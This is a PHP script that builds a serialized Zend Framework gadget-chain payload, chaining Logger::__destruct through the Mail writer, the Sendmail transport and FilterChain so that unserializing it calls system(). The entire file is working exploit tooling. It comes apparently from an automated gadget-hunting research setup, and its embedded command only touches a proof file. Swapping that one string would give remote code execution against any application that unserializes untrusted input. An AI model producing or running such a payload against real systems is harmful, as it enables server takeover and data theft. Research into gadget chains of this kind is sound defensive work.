<?php
/**
 * PHP deserialization-chain payload generator
 * project: zendframework  chain: rce-3
 * chain: Zend\Log\Logger::__destruct → Logger::__destruct -> Writer\Mail::shutdown -> Mail\Transport\Sendmail::send -> call_user_func($this->callable, ...) -> FilterChain::filter → exh/tests/rce-3.sh
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_rce-3.php > payload.ser
 */

namespace Zend\Log {
#[\AllowDynamicProperties]
class Logger {
    public $priorities;
    public $writers;
    public $processors;
    public $writerPlugins;
    public $processorPlugins;
}
}

namespace Zend\Log\Writer {
#[\AllowDynamicProperties]
class Mail {
    public $eventsToMail;
    public $mail;
    public $transport;
    public $numEntriesPerPriority;
    public $subjectPrependText;
    public $filterPlugins;
    public $formatterPlugins;
    public $filters;
    public $formatter;
    public $convertWriteErrorsToExceptions;
    public $errorsToExceptionsConversionLevel;
}
}

namespace Zend\Mail {
#[\AllowDynamicProperties]
class Message {
    public $body;
    public $headers;
    public $encoding;
}

#[\AllowDynamicProperties]
class Headers {
    public $pluginClassLoader;
    public $headersKeys;
    public $headers;
    public $encoding;
}

#[\AllowDynamicProperties]
class AddressList {
    public $addresses;
}

#[\AllowDynamicProperties]
class Address {
    public $comment;
    public $email;
    public $name;
}
}

namespace Zend\Mail\Header {
#[\AllowDynamicProperties]
class Date {
    public $value;
}

#[\AllowDynamicProperties]
class To {
    public $fieldName;
    public $addressList;
    public $encoding;
}
}

namespace Zend\Mail\Transport {
#[\AllowDynamicProperties]
class Sendmail {
    public $parameters;
    public $callable;
    public $errstr;
    public $operatingSystem;
}
}

namespace Zend\Filter {
#[\AllowDynamicProperties]
class FilterChain {
    public $filters;
}
}

namespace Zend\Log\Formatter {
#[\AllowDynamicProperties]
class Simple {
    public $format;
    public $dateTimeFormat;
}
}

namespace Zend\Stdlib {
class PriorityQueue implements \Serializable {
    // Serializable stub: serialize() returns embedded data
    public function serialize(): string { return "a:2:{i:0;a:2:{s:4:\"data\";a:2:{i:0;O:14:\"Zend\\Json\\Expr\":1:{s:13:\"\x00*\x00expression\";s:64:\"touch '/data/phpggc-hunt/projects/zendframework/exh/proof/rce-3'\";}i:1;s:10:\"__toString\";}s:8:\"priority\";i:3;}i:1;a:2:{s:4:\"data\";s:6:\"system\";s:8:\"priority\";i:2;}}"; }
    public function unserialize($data): void {}
}

class SplPriorityQueue implements \Serializable {
    // Serializable stub: serialize() returns embedded data
    public function serialize(): string { return "a:0:{}"; }
    public function unserialize($data): void {}
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Zend\\Log\\Logger'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00*\x00priorities", "\x00*\x00writers", "\x00*\x00processors", "\x00*\x00writerPlugins", "\x00*\x00processorPlugins"];
setp($v1, "priorities", [0 => "EMERG", 1 => "ALERT", 2 => "CRIT", 3 => "ERR", 4 => "WARN", 5 => "NOTICE", 6 => "INFO", 7 => "DEBUG"]);
$v12 = (new \ReflectionClass('Zend\\Log\\Writer\\Mail'))->newInstanceWithoutConstructor();
$v12->__props = ["\x00*\x00eventsToMail", "\x00*\x00mail", "\x00*\x00transport", "\x00*\x00numEntriesPerPriority", "\x00*\x00subjectPrependText", "\x00*\x00filterPlugins", "\x00*\x00formatterPlugins", "\x00*\x00filters", "\x00*\x00formatter", "\x00*\x00convertWriteErrorsToExceptions", "\x00*\x00errorsToExceptionsConversionLevel"];
setp($v12, "eventsToMail", [0 => "x"]);
$v15 = (new \ReflectionClass('Zend\\Mail\\Message'))->newInstanceWithoutConstructor();
$v15->__props = ["\x00*\x00body", "\x00*\x00headers", "\x00*\x00encoding"];
setp($v15, "body", "x");
$v17 = (new \ReflectionClass('Zend\\Mail\\Headers'))->newInstanceWithoutConstructor();
$v17->__props = ["\x00*\x00pluginClassLoader", "\x00*\x00headersKeys", "\x00*\x00headers", "\x00*\x00encoding"];
setp($v17, "pluginClassLoader", null);
setp($v17, "headersKeys", [0 => "date", 1 => "to"]);
$v23 = (new \ReflectionClass('Zend\\Mail\\Header\\Date'))->newInstanceWithoutConstructor();
$v23->__props = ["\x00*\x00value"];
setp($v23, "value", "Fri, 13 Nov 2026 13:10:07 +0000");
$v25 = (new \ReflectionClass('Zend\\Mail\\Header\\To'))->newInstanceWithoutConstructor();
$v25->__props = ["\x00*\x00fieldName", "\x00*\x00addressList", "\x00*\x00encoding"];
setp($v25, "fieldName", "To");
$v27 = (new \ReflectionClass('Zend\\Mail\\AddressList'))->newInstanceWithoutConstructor();
$v27->__props = ["\x00*\x00addresses"];
$v29 = (new \ReflectionClass('Zend\\Mail\\Address'))->newInstanceWithoutConstructor();
$v29->__props = ["\x00*\x00comment", "\x00*\x00email", "\x00*\x00name"];
setp($v29, "comment", "");
setp($v29, "email", "a@b.c");
setp($v29, "name", null);
setp($v27, "addresses", ["a@b.c" => $v29]);
setp($v25, "addressList", $v27);
setp($v25, "encoding", "ASCII");
setp($v17, "headers", [0 => $v23, 1 => $v25]);
setp($v17, "encoding", "ASCII");
setp($v15, "headers", $v17);
setp($v15, "encoding", "ASCII");
setp($v12, "mail", $v15);
$v36 = (new \ReflectionClass('Zend\\Mail\\Transport\\Sendmail'))->newInstanceWithoutConstructor();
$v36->__props = ["\x00*\x00parameters", "\x00*\x00callable", "\x00*\x00errstr", "\x00*\x00operatingSystem"];
setp($v36, "parameters", null);
$v39 = (new \ReflectionClass('Zend\\Filter\\FilterChain'))->newInstanceWithoutConstructor();
$v39->__props = ["\x00*\x00filters"];
$v40 = new \Zend\Stdlib\PriorityQueue(); // Serializable stub, data embedded in class definition
setp($v39, "filters", $v40);
setp($v36, "callable", [0 => $v39, 1 => "filter"]);
setp($v36, "errstr", null);
setp($v36, "operatingSystem", null);
setp($v12, "transport", $v36);
setp($v12, "numEntriesPerPriority", []);
setp($v12, "subjectPrependText", null);
setp($v12, "filterPlugins", null);
setp($v12, "formatterPlugins", null);
setp($v12, "filters", []);
$v49 = (new \ReflectionClass('Zend\\Log\\Formatter\\Simple'))->newInstanceWithoutConstructor();
$v49->__props = ["\x00*\x00format", "\x00*\x00dateTimeFormat"];
setp($v49, "format", "%timestamp% %priorityName% (%priority%): %message% %extra%");
setp($v49, "dateTimeFormat", "c");
setp($v12, "formatter", $v49);
setp($v12, "convertWriteErrorsToExceptions", true);
setp($v12, "errorsToExceptionsConversionLevel", 2);
setp($v1, "writers", [0 => $v12]);
$v54 = new \Zend\Stdlib\SplPriorityQueue(); // Serializable stub, data embedded in class definition
setp($v1, "processors", $v54);
setp($v1, "writerPlugins", null);
setp($v1, "processorPlugins", null);

echo hunt_ws($v1);
}
